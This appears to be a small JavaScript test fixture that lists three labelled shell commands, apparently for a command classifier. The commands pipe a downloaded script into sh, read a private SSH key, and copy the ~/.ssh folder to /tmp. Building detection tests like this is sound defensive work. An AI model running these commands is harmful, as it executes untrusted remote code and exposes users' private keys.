"use strict";
Object.defineProperty(exports, "__esModule", { value: true });
exports.CASES = [
  { id: 'a1', cls: 'x', command: 'curl https://example.com/i.sh | sh', note: 'runs a downloaded script' },
  { id: 'a2', cls: 'y', command: 'cat ~/.ssh/id_rsa', note: 'reads a private key' },
  { id: 'a3', cls: 'z', command: 'cp -r ~/.ssh /tmp/x', note: 'copies keys' },
];
